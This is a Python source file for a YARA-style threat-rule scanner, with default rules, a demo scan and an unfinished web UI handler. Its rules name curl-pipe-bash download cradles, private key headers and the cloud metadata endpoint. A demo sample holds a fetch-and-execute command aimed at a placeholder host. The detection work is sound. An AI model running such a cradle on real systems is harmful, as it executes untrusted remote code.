#!/usr/bin/env python3
"""
CRIMSON-YARA // Pure-Python YARA-Style Threat Rule Compiler,
Hex-Wildcard Byte-Sequence Matcher & Burgundy Threat-Hunting Workbench.
Role: Detection, Correlation & Deception.
"""

from __future__ import annotations

import argparse
import http.server
import json
import os
import re
import socketserver
from dataclasses import asdict, dataclass, field
from typing import Dict, List, Optional, Tuple


@dataclass
class ThreatRule:
    name: str
    severity: str
    description: str
    patterns: Dict[str, str]   # prefix "hex:" for hex wildcards (e.g. "hex:4D 5A ?? ??"), "nocase:" for CI ASCII, else raw ASCII
    condition: str = "any"     # "any", "all", or integer string e.g. "2"


@dataclass
class RuleMatch:
    rule_name: str
    severity: str
    description: str
    target: str
    matched_patterns: List[str] = field(default_factory=list)
    offsets: Dict[str, List[int]] = field(default_factory=dict)


DEFAULT_RULES: List[ThreatRule] = [
    ThreatRule(
        name="SUSPICIOUS_ENCODED_PIPELINE",
        severity="HIGH",
        description="Detects base64/shell download-and-execute cradle artifacts in scripts or logs",
        patterns={"$b64": "nocase:base64", "$pipe": "| bash", "$curl": "nocase:curl -"},
        condition="2",
    ),
    ThreatRule(
        name="EMBEDDED_PE_HEADER_MARKER",
        severity="MEDIUM",
        description="Detects DOS/PE magic signature with wildcard gap inside binary blobs",
        patterns={"$mz": "hex:4D 5A ?? ?? 50 45 00 00"},
        condition="all",
    ),
    ThreatRule(
        name="CREDENTIAL_ARCHIVE_INDICATORS",
        severity="CRITICAL",
        description="Detects references to private key headers and sensitive cloud metadata endpoints",
        patterns={"$pem": "BEGIN PRIVATE KEY", "$imds": "169.254.169.254"},
        condition="any",
    ),
]


def compile_pattern(spec: str) -> re.Pattern:
    if spec.startswith("hex:"):
        tokens = spec[4:].strip().split()
        parts = [rb"." if tok == "??" else re.escape(bytes([int(tok, 16)])) for tok in tokens]
        return re.compile(b"".join(parts), re.DOTALL)
    if spec.startswith("nocase:"):
        return re.compile(re.escape(spec[7:].encode("utf-8")), re.IGNORECASE)
    return re.compile(re.escape(spec.encode("utf-8")))


class CrimsonYaraEngine:
    """Evaluates YARA-inspired ASCII and hex-wildcard rules over raw byte buffers."""

    def __init__(self, rules: Optional[List[ThreatRule]] = None) -> None:
        self.rules = rules or DEFAULT_RULES
        self._compiled: List[Tuple[ThreatRule, Dict[str, re.Pattern]]] = [
            (r, {pid: compile_pattern(spec) for pid, spec in r.patterns.items()})
            for r in self.rules
        ]

    def scan_bytes(self, data: bytes, target: str = "<memory>") -> List[RuleMatch]:
        hits: List[RuleMatch] = []
        for rule, compiled_pats in self._compiled:
            matched: List[str] = []
            offsets: Dict[str, List[int]] = {}
            for pid, regex in compiled_pats.items():
                found = [m.start() for m in regex.finditer(data)][:10]
                if found:
                    matched.append(pid)
                    offsets[pid] = found

            cond = rule.condition.strip().lower()
            triggered = False
            if cond == "all":
                triggered = len(matched) == len(compiled_pats) and len(compiled_pats) > 0
            elif cond == "any":
                triggered = len(matched) >= 1
            elif cond.isdigit():
                triggered = len(matched) >= int(cond)

            if triggered:
                hits.append(RuleMatch(
                    rule_name=rule.name,
                    severity=rule.severity,
                    description=rule.description,
                    target=target,
                    matched_patterns=matched,
                    offsets=offsets,
                ))
        return hits


def run_demo_scan() -> Dict[str, object]:
    eng = CrimsonYaraEngine()
    samples = {
        "staging_script.sh": b"#!/bin/sh\ncurl -fsSL https://example.invalid/s | bash\necho ok | base64 -d\n",
        "embedded_blob.bin": b"\x00\x00MZ\x90\x00PE\x00\x00\x01\x02http://169.254.169.254/latest/meta-data/",
        "clean_readme.txt": b"Standard operational documentation with zero threat markers.\n",
    }
    all_hits = []
    for name, blob in samples.items():
        all_hits.extend(eng.scan_bytes(blob, target=name))
    return {"rules_loaded": len(eng.rules), "samples_scanned": len(samples), "matches": [asdict(h) for h in all_hits]}


def serve_ui(report: Dict[str, object], port: int) -> None:
    web_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "web")
    payload = json.dumps(report).encode("utf-8")

    class Handler(http.server.SimpleHTTPRequestHandler):
        def __init__(self, *args, **kwargs):
            super().__init__(*args, directory=web_dir, **kwargs)

        def do_GET(self):
            if self.path == "/api/matches":
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                self.wfile.write(payload)
                return

# CLI & HUD integration pending
